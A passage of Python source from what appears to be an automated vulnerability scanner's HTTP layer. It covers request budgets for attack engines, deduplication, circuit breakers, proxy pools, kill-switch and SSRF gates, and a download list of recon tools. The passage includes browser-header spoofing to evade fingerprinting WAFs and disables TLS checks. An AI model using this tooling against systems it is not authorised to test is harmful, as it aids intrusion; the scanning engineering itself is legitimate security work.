    # 436/436 gap. Only evidence paths pass no_dedup; ordinary scanning is unchanged.
    _no_dedup = bool(kwargs.pop('no_dedup', False))
    # 2026-11-04：引擎标识由本层消费（绝不外发 aiohttp——TypeError 同型事故防线，
    # 与 no_dedup/_inv_nonce 同族）。用于预算保底池：核心引擎常规预算耗尽后仍可
    # 消耗保底份额（见 _CORE_ATTACK_ENGINES / http_budget_exhausted）。
    _engine = str(kwargs.pop('engine', '') or '')
    # 2026-10-31 P0：`_` 前缀 kwargs 是**编排层伪参数**，不是 aiohttp 参数。
    # 现场证据：business_logic_engine.py:363 每一腿都塞 `_inv_nonce=uuid4().hex`
    # 用于绕 core/scanner.py 的响应缓存（缓存 key 在 scanner 侧已算完，此处不再需要），
    # 但本函数此前原样 `**kwargs` 透传到 `ClientSession.request()`
    # ⇒ TypeError("unexpected keyword argument '_inv_nonce'")
    # ⇒ safe_request 的 except 兜成 warning + 重试 + 最终 None
    # ⇒ 业务不变量路 C 的每一条腿都读成"未拿到响应" ⇒ 该引擎 100% 零命中。
    # 与 no_dedup 同族处理：由本层消费，绝不外发。任何 `_` 开头的都按伪参数处理。
    for _pseudo_k in [k for k in kwargs if k.startswith('_')]:
        kwargs.pop(_pseudo_k, None)
    if not _no_dedup and http_dedup_should_skip(method, url, _req_body, headers):
        # 2026-10-20：命中回放记录时返回**第 1 次的真实响应**（仍然不出网），
        # 否则退回原哨兵语义（无记录/过期/记录本身是哨兵 ⇒ 不重放、不编造）。
        _replay = _dedup_replay(method, url, _req_body, headers)
        if _replay is not None:
            return _replay
        return 0, "[REQUEST-DEDUPLICATED] 与近期请求完全相同，已跳过", {}
    if http_breaker_tripped(url):
        return 0, "[REQUEST-BREAKER] %s 熔断冷却中，跳过（剩余 %.0fs）" % (
            _target_host(url), http_breaker_remaining(url)), {}
    if http_budget_exhausted(url, _engine):
        # 2026-10-22 文案 bug 修复：原打印静态 settings 值（默认 0 ⇒ "上限 0"），
        # 而实际生效的是 effective_http_budget（自动分档 300~80000）。
        # 哨兵文本会被引擎当响应体做证据，报错值 = 误导复核者、也会掩盖真实预算口径。
        return 0, "[REQUEST-BUDGET] %s 已达单目标请求预算上限 %d，跳过" % (
            _target_host(url), int(effective_http_budget(url))), {}
    # 保底记账判定必须在常规计数**之前**：「常规已满」是本次放行前的状态（放
    # 在 _count_http_request 之后会把填满预算的最后一个常规请求错记成保底消耗
    # ⇒ 保底池被常规偷走一格，2026-11-04 E2E 实测抓出，纯查询单测盖不住）。
    _floor_pass = False
    _floor_host = ""
    if (
        _engine.strip().lower() in _CORE_ATTACK_ENGINES
        and not _budget_host_exempt(url)
        and _budget_floor_applies(url)
    ):
        try:
            _floor_budget = effective_http_budget(url)
            _floor_host = _target_host(url)
            if (
                _floor_budget > 0
                and _floor_host
                and _HTTP_REQ_COUNT.get(_floor_host, 0) >= _floor_budget
            ):
                _floor_pass = True  # 本次放行走的是保底份额 ⇒ 计数后扣减
        except Exception:  # noqa: BLE001 - 保底记账失败绝不影响主流程
            _floor_pass = False
    _count_http_request(url)
    if _floor_pass and _floor_host:
        _HTTP_FLOOR_COUNT[_floor_host] = _HTTP_FLOOR_COUNT.get(_floor_host, 0) + 1

    # 2026-10-22：本机回环豁免（FN3 主因之一）。全局 2 rps 与 per-engine 76.5s 预算
    # 不相容：单引擎 ~33 请求、5 worker 并发时排队累计 790.68s，直接吃光 deadline。
    # 回环目标（靶场/本地服务）无政策限速语义 ⇒ 跳过等待，但仍计数、仍过预算闸。
    if not _is_loopback_host(_target_host(url)):
        await _global_rate_limit.acquire()

    # 合规：任何请求路径都必须带配置的 User-Agent（政策强制，如 HackerOne 的
    # audibleresearcher_<h1name>），调用方未显式指定时兜底注入。
    headers = dict(headers or {})
    headers.setdefault('User-Agent', settings.user_agent)
    # 2026-09-25：指纹型 WAF 对抗——补齐真实浏览器全套请求头（见 _enrich_browser_fingerprint）。
    _enrich_browser_fingerprint(headers, url)

    # 代理解析：必须区分"**没传** proxy"与"**显式传 None**（明确要直连）"。
    # 见 docs/records/incidents/2026-09-12-proxy-none-sentinel.md —— 旧写法
    # `proxy or settings.proxy or 池` 会让 `async_get(url, proxy=None)` 依旧走配置代理
    # ⇒ "直连重试"（phases_recon 兜底）实际还在用同一个坏代理重试，等于没兜底
    # （真实目标上表现为静默零结果）。故用 `_UNSET` 哨兵做三态判别。
    _sentinel = kwargs.pop('proxy', _UNSET)
    if _sentinel is _UNSET:
        proxy = settings.proxy or _pool_active_proxy()
    else:
        proxy = _sentinel or None  # 显式 None / "" → 直连
    parsed = urllib.parse.urlparse(url)
    if parsed.hostname in ['127.0.0.1', 'localhost']:
        proxy = None
    if proxy:
        kwargs['proxy'] = proxy

    # 2026-11-05（爬虫 Session is closed 翻案·方案A 的**撤回**）：
    # 曾经的写法是「调用方手里的 session 已 closed ⇒ 落回共享会话重发」。
    # 该写法被既有守卫 `tests/test_self_inflicted_breaker_guard.py::
    # test_closed_session_does_not_increment_target_failure` 明确钉死为**缺陷**：
    # 已关闭的会话必须**如实抛** `Session is closed`（status 0 + 错误文本）且
    # **不涨**目标失败计数——「换个会话偷偷重发」会把「我们的会话被关了」伪装成
    # 「这次请求正常」，既吞掉真实故障，也让计数与实际出网次数脱钩。
    # ⇒ 这里**不做**落回；`except Exception` 分支的 `_is_self_inflicted_error`
    # 守卫（utils.py:3206-3211）负责保证它不计入目标失败、不触发自我熔断。
    # 真正的根因修复在别处：
    #   ① 租约化——`core/scanner.py` / `core/verification_gateway.py` 改用
    #      `shared_session_lease()`，不再在 finally 里关掉别人还在用的共享会话；
    #   ② 目标归一化——`get_shared_session()` slow path 的 `_norm_t`（:800）
    #      抹平尾斜杠差异，避免「同一目标的两种写法」被误判成切目标而关会话。
    # （防御式取值的教训：`session.closed` 对测试替身（`_RecordingSession` /
    #   `_ArchiveFakeSession`）不存在，直接读会 AttributeError 把 17 条守卫
    #   一起打红；本文件其它 `.closed` 读取点都已用 `getattr` 兜底。）
    if session is None and use_shared:
        session = await get_shared_session()

    effective_retries = 0 if no_retry else max_retries

    # 方案 B：归档开关只在出口读一次（关闭时后续只多一次局部布尔判断）。
    _archive_on = bool(settings.http_archive)
    _archive_t0 = time.perf_counter() if _archive_on else 0.0

    def _arch_fail(err: str) -> None:
        """归档"请求失败/无响应"（超时、拒连、TLS/WAF 掐断同样值得排查）。"""
        if _archive_on:
            _archive_http_exchange(
                method, url, headers,
                kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                None, (time.perf_counter() - _archive_t0) * 1000.0, error=err,
            )

    _proto_retry_done = False  # 协议解析错（HTTP/2 起始行等）只重放一次，避免放大请求

    for attempt in range(effective_retries + 1):
        global _LAST_REQUEST_TS
        _LAST_REQUEST_TS = time.time()  # 心跳：真实发请求的时间戳（供进度可见性）
        try:
            current_timeout = timeout * (1 + settings.http_retry_timeout_growth * attempt) if not no_retry else timeout
            if session is not None:
                async with session.request(
                    method, url,
                    headers=headers or {},
                    ssl=False,
                    timeout=aiohttp.ClientTimeout(total=current_timeout, connect=settings.http_connect_timeout),
                    **kwargs
                ) as resp:
                    _result = await _read_response(resp)
            else:
                async with aiohttp.ClientSession() as temp_session:
                    async with temp_session.request(
                        method, url,
                        headers=headers or {},
                        ssl=False,
                        timeout=aiohttp.ClientTimeout(total=current_timeout, connect=settings.http_connect_timeout),
                        **kwargs
                    ) as resp:
                        _result = await _read_response(resp)
            if _archive_on:
                _archive_http_exchange(
                    method, url, headers,
                    kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                    _result, (time.perf_counter() - _archive_t0) * 1000.0,
                )
            # 2026-09-21：目标 429 ⇒ 立即降速（AIMD 乘性减）；成功（<400）⇒ 静默期后缓慢回升
            try:
                if isinstance(_result, tuple) and _result:
                    _st429 = int(_result[0] or 0)
                    if _st429 == 429:
                        _http_bucket_feedback(url, _st429)
                        note_target_429(url)
                    elif 0 < _st429 < 400:
                        _http_bucket_feedback(url, _st429)
                        note_target_ok()
                        note_target_success(url)
                    elif _st429 == 0 or _st429 >= 500:
                        # 只有「目标无响应(0)」或「服务端故障(5xx)」才算"目标不合作"。
                        # 4xx（404/401/403/406…）说明目标**活着并正常应答**，是扫描常态
                        # —— 敏感路径探测/目录爆破/指纹轮询必然产生大量 404；此前把它们
                        # 也计入失败 ⇒ 连续 25 个 404 就打开熔断 60s，扫描器**自断粮草**。
                        # 实测（2026-09-30 本地靶场 local_lab）：72 个真值端点跑出 161 次
                        # 伪失败、2 个端点结论不可信。429 已在上方单独处理（AIMD 降速）。
                        note_target_fail(url)
                        _http_bucket_feedback(url, _st429)
                    else:
                        # 其余 4xx：目标有响应 ⇒ 清零连续失败计数（熔断自愈）。
                        note_target_success(url)
            except Exception:  # noqa: BLE001
                pass
            # 2026-10-18：真实拿到响应后才登记去重（失败不登记，见 _dedup_mark），
            # 证据/探针请求因此不会被同 URL 的基线请求换成哨兵。
            # 2026-10-20：同一处顺带登记**可回放副本**（_dedup_resp_record）——
            # 只多存一份 (status, text, headers)，不改出网决策；去重命中时由
            # _dedup_replay 取回，避免把"和刚才一样的证据"降级成"没有证据"。
            if not _no_dedup:
                _dedup_mark(method, url, _req_body, headers)
                _dedup_resp_record(method, url, _req_body, headers, _result)
            return _result

        except asyncio.TimeoutError as e:
            note_target_fail(url)
            if no_retry:
                _arch_fail(f"Timeout after {timeout}s")
                return 0, f"[REQUEST-FAILED] Timeout after {timeout}s", {}
            if attempt < effective_retries:
                await asyncio.sleep(settings.http_retry_backoff_base ** attempt + random.uniform(0, settings.http_retry_backoff_jitter))
                continue
            _arch_fail(str(e))
            return 0, f"[REQUEST-FAILED] Timeout after {timeout}s", {}

        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            # 2026-11-04：`Session is closed` 不记目标失败（自我熔断，见
            # `_is_self_inflicted_error` 的 docstring 与本文件顶部事故链）。
            # 判据只认「本进程会话状态」类文本，目标侧 5xx/连接重置照旧计数。
            if not _is_self_inflicted_error(e):
                note_target_fail(url)
            # 见 docs/records/incidents/2026-09-20-protocol-parse-error-retry.md ——
            #   **协议解析错专用兜底**：实测（pornbox 真扫）连接池里被污染的 keep-alive 连接
            #   会让对端以 `HTTP/2 200 OK` 这类起始行回包，aiohttp 抛 `Bad status line:
            #   Expected dot` ⇒ 复用该连接会让整批请求全灭（归档里连续 status 0、引擎全静默）。
            #   处置：换**全新会话/全新连接**（同代理、同 SSL 策略）重放一次；仍失败才走原有
            #   兜底。仅触发一次，避免放大请求。
            if (not _proto_retry_done) and _is_protocol_parse_error(e):
                _proto_retry_done = True
                try:
                    _fresh = aiohttp.ClientSession(
                        connector=aiohttp.TCPConnector(ssl=False, limit=2)
                    )
                    try:
                        async with _fresh.request(
                            method, url,
                            headers=headers or {},
                            ssl=False,
                            timeout=aiohttp.ClientTimeout(total=timeout, connect=settings.http_connect_timeout),
                            **kwargs
                        ) as _resp:
                            _fresh_result = await _read_response(_resp)
                        logger.warning(
                            f"♻️ [协议解析错] 新连接重放成功 {method} {url} "
                            f"（原错误: {str(e)[:60]}）"
                        )
                        if _archive_on:
                            _archive_http_exchange(
                                method, url, headers,
                                kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                                _fresh_result, (time.perf_counter() - _archive_t0) * 1000.0,
                            )
                        try:
                            if isinstance(_fresh_result, tuple) and _fresh_result \
                                    and int(_fresh_result[0] or 0) == 429:
                                note_target_429(url)  # 2026-09-21：429 降速（重放路径同样要管）
                        except Exception:  # noqa: BLE001
                            pass
                        return _fresh_result
                    finally:
                        await _fresh.close()
                except Exception as _fresh_err:  # noqa: BLE001
                    audit_suppressed()
                    e = _fresh_err  # 用新错误继续走原兜底（失败文本更贴近事实）
            if no_retry:
                _arch_fail(f"Network error: {str(e)[:50]}")
                return 0, f"[REQUEST-FAILED] Network error: {str(e)[:50]}", {}
            if attempt < effective_retries:
                await asyncio.sleep(settings.http_retry_backoff_base ** attempt + random.uniform(0, settings.http_retry_backoff_jitter))
                continue
            _arch_fail(str(e))
            return 0, f"[REQUEST-FAILED] {str(e)[:200]}", {}

    return 0, "[REQUEST-FAILED] Max retries exceeded", {}


def is_timeout_result(resp) -> bool:
    """判断 async_get/async_post 的返回值是否代表「请求超时」。

    见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— `_http_request`
    把 `asyncio.TimeoutError` **吞成返回值** `(0, "[REQUEST-FAILED] Timeout after …s", {})`
    **从不抛异常** ⇒ 引擎里所有 `except asyncio.TimeoutError` 都是死分支，且真实超时时探针
    拿到的是 **status 0**（目标挂死时静默零发现）。需要判超时的引擎应改用本函数。

    判据（契约，留在本文件）：status 为 0/None 且文本含 `Timeout after`
    （`_http_request` 的固定编码）。
    """
    try:
        if isinstance(resp, (tuple, list)):
            status = resp[0] if len(resp) > 0 else None
            text = resp[1] if len(resp) > 1 else ""
        else:
            status = getattr(resp, "status", None)
            text = ""
    except Exception:  # noqa: BLE001 - 判定函数不得抛
        return False
    try:
        return int(status or 0) == 0 and "Timeout after" in str(text)
    except (TypeError, ValueError):
        return False


async def _read_capped(resp: aiohttp.ClientResponse, limit: int) -> Tuple[bytes, bool]:
    """读满响应体（上限 limit 字节），返回 (原始字节, 是否截断)。

    见 docs/records/incidents/2026-09-15-stream-reader-short-read.md —— aiohttp 的
    ``StreamReader.read(n)`` **只要缓冲里有数据就返回**，并不保证读满 n 字节——旧写法
    ``read(MAX_RESPONSE_SIZE + 1)`` 因此把 1MB 响应静默截断成首个 chunk（实测 130915 字节），
    表现为：① 大页面证据/分析不完整；② 基线走完整文本、攻击响应被截断 ⇒ 长度差被误判为
    "响应长度异常变化"（误报）。这里改为循环读到 EOF 或达到上限，内存占用上限 = limit + 一个 chunk。
    """
    chunks: List[bytes] = []
    total = 0
    truncated = False
    while True:
        chunk = await resp.content.read(_READ_CHUNK)
        if not chunk:
            break
        chunks.append(chunk)
        total += len(chunk)
        if total >= limit:
            truncated = True
            break
    return b"".join(chunks), truncated


async def _read_response(resp: aiohttp.ClientResponse) -> Tuple[int, str, Dict]:
    content_length = resp.headers.get('Content-Length')
    if content_length:
        try:
            cl = int(content_length)
            if cl > MAX_RESPONSE_SIZE:
                raw, _ = await _read_capped(resp, MAX_RESPONSE_SIZE)
                text = raw.decode('utf-8', errors='ignore')
                text += "\n... [截断: 响应体过大]"
                return resp.status, text, _CIHeaders(resp.headers)
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            audit_suppressed()

    try:
        raw, truncated = await _read_capped(resp, MAX_RESPONSE_SIZE + 1)
        if truncated or len(raw) > MAX_RESPONSE_SIZE:
            raw = raw[:MAX_RESPONSE_SIZE]
            text = raw.decode('utf-8', errors='ignore')
            text += "\n... [截断]"
        else:
            text = raw.decode('utf-8', errors='ignore')
    except UnicodeDecodeError:
        text = raw.decode('latin-1', errors='ignore')
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        text = await resp.text(errors='ignore')

    return resp.status, text, _CIHeaders(resp.headers)


# ============================================================
# HTTP 快捷方法
# ============================================================
def _pool_active_proxy() -> Optional[str]:
    """P3-4: settings.proxy 为空时从代理池取最优可用代理（失败静默返回 None）。"""
    try:
        from vulnclaw.core.proxy_pool import get_active_proxy
        return get_active_proxy()
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return None


async def async_get(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('GET', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_post(url: str, data=None, json=None, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    kwargs['data'] = data
    kwargs['json'] = json
    return await _http_request('POST', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_put(url: str, data=None, json=None, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    kwargs['data'] = data
    kwargs['json'] = json
    return await _http_request('PUT', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_delete(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('DELETE', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_options(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('OPTIONS', url, session, headers, timeout, no_retry=no_retry, **kwargs)


# ============================================================
# 同步 HTTP（兼容旧代码）
# ============================================================
def sync_get(url: str, **kwargs) -> Tuple[int, str, Dict]:
    try:
        import requests
    except ImportError:
        return 0, "requests 未安装", {}

    kwargs.setdefault('timeout', settings.timeout)
    kwargs.setdefault('headers', {'User-Agent': settings.user_agent})
    kwargs.setdefault('verify', False)

    _proxy = settings.proxy or _pool_active_proxy()
    if _proxy:
        kwargs.setdefault('proxies', {'http': _proxy, 'https': _proxy})

    # 执行控制平面两道闸（与 httpx / aiohttp 两条通道**同序**：
    # kill -> egress/ssrf -> budget）。本通道（requests 同步出口）此前两道闸都**没有**
    # 执行点 ⇒ 同步出口可绕过急停与请求预算。判定/计数/落账全部复用既有唯一实现。
    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    _budget_blocked = _request_budget_block_reason(url)
    if _budget_blocked:
        return 0, f"[REQUEST-BUDGET] {_budget_blocked}", {}

    _t0 = time.perf_counter()
    try:
        resp = requests.get(url, **kwargs)
        _result = (resp.status_code, resp.text, _CIHeaders(resp.headers))
    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        # 失败文本加 `[REQUEST-FAILED]` 前缀：异常原文不是服务端响应，
        # 引擎的错误特征匹配必须先识别它（否则一次客户端报错会被当"服务端错误回显"）
        _result = (0, f"[REQUEST-FAILED] {str(e)[:200]}", {})
    # 方案 B：同步出口同样收口（开关关闭时 _archive_http_exchange 首行即返回）
    _archive_http_exchange(
        'GET', url, kwargs.get('headers'),
        kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
        _result, (time.perf_counter() - _t0) * 1000.0,
    )
    return _result


def sync_post(url: str, **kwargs) -> Tuple[int, str, Dict]:
    try:
        import requests
    except ImportError:
        return 0, "requests 未安装", {}

    kwargs.setdefault('timeout', settings.timeout)
    kwargs.setdefault('headers', {'User-Agent': settings.user_agent})
    kwargs.setdefault('verify', False)

    _proxy = settings.proxy or _pool_active_proxy()
    if _proxy:
        kwargs.setdefault('proxies', {'http': _proxy, 'https': _proxy})

    # 执行控制平面两道闸（与 httpx / aiohttp 两条通道**同序**：
    # kill -> egress/ssrf -> budget）。本通道（requests 同步出口）此前两道闸都**没有**
    # 执行点 ⇒ 同步出口可绕过急停与请求预算。判定/计数/落账全部复用既有唯一实现。
    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    _budget_blocked = _request_budget_block_reason(url)
    if _budget_blocked:
        return 0, f"[REQUEST-BUDGET] {_budget_blocked}", {}

    _t0 = time.perf_counter()
    try:
        resp = requests.post(url, **kwargs)
        _result = (resp.status_code, resp.text, _CIHeaders(resp.headers))
    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        _result = (0, f"[REQUEST-FAILED] {str(e)[:200]}", {})
    # 方案 B：同步出口同样收口（开关关闭时 _archive_http_exchange 首行即返回）
    _archive_http_exchange(
        'POST', url, kwargs.get('headers'),
        kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
        _result, (time.perf_counter() - _t0) * 1000.0,
    )
    return _result


# ============================================================
# 协程安全执行（P3-12：收敛 asyncio.run 混用）
# ============================================================
def run_sync(coro):
    """在同步上下文安全运行协程（P3-12，2026-09-15）。

    为什么需要：`asyncio.run()` 在"已有运行中事件循环"的线程里会直接抛
    RuntimeError（例如 async 上下文中被同步工具函数调用），是潜在崩溃点。
    本函数统一处理两种情况：
      · 当前线程无运行循环 → 直接 asyncio.run（等价原行为，绝大多数入口路径）；
      · 当前线程有运行循环 → 新线程 + 独立事件循环执行并等待结果。

    注意：协程若持有绑定当前 loop 的资源（如当前 loop 的 aiohttp session），
    不可跨线程复用 —— 此类调用点（引擎内 `resp.text()`）保持原生 asyncio.run
    并附注释说明，不在此 helper 覆盖范围。
    """
    import asyncio as _asyncio
    try:
        _asyncio.get_running_loop()
    except RuntimeError:
        return _asyncio.run(coro)
    import concurrent.futures
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(lambda: _asyncio.run(coro)).result()


def sync_resp_text(resp) -> str:
    """同步取响应文本（**不启动事件循环**；P3-12 收敛引擎内 asyncio.run）。

    背景：引擎的同步解析函数曾用 `asyncio.run(resp.text())` —— 在事件循环内
    调用会直接抛 RuntimeError；且 aiohttp response 绑定创建它的 loop，
    也不能换线程跑（run_sync 不适用）。规则：
      ① tuple（引擎惯用 (status, text, headers)）→ 取 text；
      ② aiohttp response 且 body 已读（_body 非 None）→ 直接解码；
      ③ 其余（body 未读/未知对象）→ 空串（宁可空串，绝不炸/阻塞）。
    """
    try:
        if isinstance(resp, tuple):
            return resp[1] if len(resp) > 1 and resp[1] else ""
        body = getattr(resp, "_body", None)
        if body is None:
            return ""
        if isinstance(body, bytes):
            return body.decode("utf-8", errors="replace")
        return str(body)
    except Exception:  # noqa: BLE001
        return ""


# ============================================================
# 安全命令执行（列表传参）
# ============================================================
async def run_cmd_async(cmd: List[str], timeout: int = 120) -> Tuple[int, str, str]:
    if not isinstance(cmd, list):
        raise ValueError("cmd 必须为列表")
    if not cmd:
        raise ValueError("cmd 列表不能为空")

    logger.debug(f"执行命令: {' '.join(cmd)}")

    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        try:
            stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            return proc.returncode, stdout.decode(errors='ignore'), stderr.decode(errors='ignore')
        except asyncio.TimeoutError:
            proc.kill()
            await proc.wait()
            return -1, "", f"Timeout after {timeout}s"
        except asyncio.CancelledError:
            # 2026-10-04：取消路径（阶段 timebox / Ctrl+C 后 asyncio.run 取消在途任务）
            # 必须单独处理——`except Exception` 捕不到 CancelledError（Py3.8 起继承
            # BaseException）⇒ 子进程继续在后台跑并占住管道句柄。裸 raise 保持取消语义。
            await kill_subprocess_on_timeout(proc)
            raise
    except FileNotFoundError:
        return -1, "", f"FileNotFound: {cmd[0]}"
    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return -1, "", str(e)


# ============================================================
# 工具路径
# ============================================================
_TOOL_CACHE = {}
#: 工具解析缓存的新鲜度指纹（2026-10-14 平台化改造，见 `tool_env_fingerprint`）。
#: 注意：`_TOOL_CACHE` **必须保持是普通 dict** —— `tests/test_tool_path_resolution.py`
#: 的 autouse fixture 直接 `.clear()` 它，并有 `isinstance(..., dict)` 的结构断言。
_TOOL_CACHE_STAMP = None
# 已提示过的缺失工具，避免刷屏
_TOLD_MISSING = set()
THIRDPARTY_SETUP_HINT = "运行  python scan.py setup --download-thirdparty  自动下载补齐"


def tool_env_fingerprint():
    """工具「解析环境」的目录指纹：`thirdparty/` 与 venv `Scripts`/`bin` 的 mtime_ns。

    2026-10-14 平台化改造（扩展性）：此前 `_TOOL_CACHE` 是**永久缓存**，且
    **负结果（None）同样被永久记住** ⇒ 进程运行期间往 `thirdparty/` 拷入新工具后，
    `get_tool_path` / `tool_available` 仍返回 None，直到**重启进程**才可见。
    对「拷一个二进制 + 声明一条 YAML 即可扩展」的平台目标而言这是硬阻塞。

    只取这两个目录**自身**的 mtime（不递归、不遍历），代价是两次 `os.stat`，
    相对 `get_tool_path` 内部本就要做的 `shutil.which`（多次 stat + PATH 扫描）
    可忽略。**不做节流**：节流会引入时序不确定性，而本函数是纯观测，无副作用。

    目录不存在 → 记 0（保持确定性，不抛异常）。
    """
    stamps = []
    for d in (str(settings.thirdparty_dir), _interpreter_bin_dir() or ""):
        try:
            stamps.append(os.stat(d).st_mtime_ns)
        except OSError:
            stamps.append(0)
    return tuple(stamps)


# =====================================================================
# 第三方工具清单：从各自官方 GitHub Release 下载（稳定版 URL）
#   - url_fmt 里占位符 {ver} {ext}
#   - Windows ext = zip（绝大多数）；Linux/macOS 用 tar.gz
#   - bin_map：压缩包里的可执行文件相对路径 -> thirdparty/ 下最终目标文件名
# =====================================================================
THIRDPARTY_TOOLS = [
    {
        "name": "nuclei",
        # 2026-11-01：此前记 3.3.8，与本机 `thirdparty/nuclei.exe -version`
        # 自报的 v3.11.1 不符（下载清单与治目 tool_directory.yaml 也已同步到 3.11.1）。
        # 版本号必须与实际二进制一致，否则 --download-thirdparty 会把旧版当新版装。
        "ver": "3.11.1",
        "owner": "projectdiscovery",
        "repo": "nuclei",
        "bin": {
            "win": "nuclei.exe",
            "linux": "nuclei",
            "darwin": "nuclei",
        },
        "post_update_templates": True,
    },
    {
        "name": "subfinder",
        "ver": "2.6.6",
        "owner": "projectdiscovery",
        "repo": "subfinder",
        "bin": {
            "win": "subfinder.exe",
            "linux": "subfinder",
            "darwin": "subfinder",
        },
    },
    {
        "name": "httpx",
        "ver": "1.6.9",
        "owner": "projectdiscovery",
        "repo": "httpx",
        "bin": {
            "win": "httpx.exe",
            "linux": "httpx",
            "darwin": "httpx",
        },
    },
    {
        "name": "interactsh-client",
        "ver": "1.1.10",
        "owner": "projectdiscovery",
        "repo": "interactsh",
        "bin": {
            "win": "interactsh-client.exe",
            "linux": "interactsh-client",
            "darwin": "interactsh-client",
        },
    },
    {
        "name": "ffuf",
        "ver": "2.1.0",
        "owner": "ffuf",
        "repo": "ffuf",
        "bin": {
            "win": "ffuf.exe",
            "linux": "ffuf",
            "darwin": "ffuf",
        },
    },
    # 2026-09-17 移除 assetfinder 下载条目：工具已下线（subfinder 覆盖度为其 3-5 倍）
    {
        "name": "trivy",
        # 见 docs/records/incidents/2026-09-18-trivy-version-no-binary.md —— 原为 0.59.1：
        #   该 tag **只发布源码包、没有任何二进制资产**（实测 releases/expanded_assets/v0.59.1
        #   仅返回 archive/refs/tags/*）⇒ 下载 URL 无论怎么拼都是 404（3 轮 × 3 镜像全失败）。
        #   资产命名模板本身是对的（`trivy_<ver>_windows-64bit.zip`），故只换版本号；
        #   0.74.0 为实测 latest 且确认存在 `trivy_0.74.0_windows-64bit.zip`。
        "ver": "0.74.0",
        "owner": "aquasecurity",
        "repo": "trivy",
        "bin": {
            "win": "trivy.exe",
            "linux": "trivy",
            "darwin": "trivy",
        },
    },
    # -------- 爬虫/历史数据工具（方案②：补全真扫缺件；下载失败自动降级，不阻塞） --------
    # 2026-10-15 移除 waybackurls / gospider / waybackrobots 下载条目 —— 见
    # _runtime_cache/verify/acc/TOOLS_10_GAP.md §4/§5/§6：三者与 gau、katana/rad 冗余
    # （waybackurls 实测 12.4s → 0 行；waybackrobots 0.1–0.2s → 0 行 = 未发网络请求；
    #  gospider 是 katana/rad 之外的边际第三个爬虫），且已从治目与全部清单删除 ⇒
    # 一并移除下载条目，避免 `--download-thirdparty` 继续把已退役的工具装回来。
    {
        "name": "gau",
        "ver": "2.0.9",
        "owner": "lc",
        "repo": "gau",
        "bin": {
            "win": "gau.exe",
            "linux": "gau",
            "darwin": "gau",
        },
    },
    {
        "name": "katana",
        "ver": "1.1.3",
        "owner": "projectdiscovery",
        "repo": "katana",
        "bin": {
            "win": "katana.exe",
            "linux": "katana",
            "darwin": "katana",
        },
    },
    # -------- 2026-09-17 补录：修复 recon 里「已接线但二进制缺失」的端点发现增强 --------
    # 见 docs/records/incidents/2026-09-11-declared-not-wired.md —— 同型：modules/recon.py 的
    #   _detect_cdn / _file_ffuzz / _unfurl_stats / _dedup_with_anew 早已写好并调用 run_tool(...)，
    #   只是二进制从未下载过（_check_tool 返回 False 即静默跳过、不报错 ⇒ 问题长期不可见）。
    # 版本号取自 GitHub API 实测的 latest release tag，资产命名已逐个核对。
    {
        "name": "cdncheck",
        "ver": "1.3.1",
        "owner": "projectdiscovery",
        "repo": "cdncheck",
        "bin": {
            "win": "cdncheck.exe",
            "linux": "cdncheck",
            "darwin": "cdncheck",
        },
    },
    {
        "name": "unfurl",
        "ver": "0.4.3",
        "owner": "tomnomnom",
        "repo": "unfurl",
        "bin": {
            "win": "unfurl.exe",
            "linux": "unfurl",
            "darwin": "unfurl",
        },
    },
    {
        "name": "anew",
        "ver": "0.1.1",
        "owner": "tomnomnom",
        "repo": "anew",
        "bin": {
            "win": "anew.exe",
            "linux": "anew",
            "darwin": "anew",
        },
    },
]


def _tp_os_key() -> str:
    if os.name == "nt":
        return "win"
    if sys.platform == "darwin":
        return "darwin"
    return "linux"


def _tp_arch_suffix() -> str:
    """返回 Release 文件名里常见的 arch 后缀段（不含平台）"""
    import struct
    bits = struct.calcsize("P") * 8
    machine = (os.environ.get("PROCESSOR_ARCHITECTURE") or platform.machine() or "").lower()
    if bits == 32 or machine in ("x86", "i386", "386"):
        return "386"
    # arm64 分支
    if "arm" in machine or "aarch" in machine:
        return "arm64"
    return "amd64"


_TP_UA = "VULNCLAW-setup/0.2"
# 本进程内判死的下载源（连接级失败标记，避免同一批里后续工具反复撞墙）
_TP_DEAD_CANDIDATES: set = set()


def _tp_mirrors() -> list:
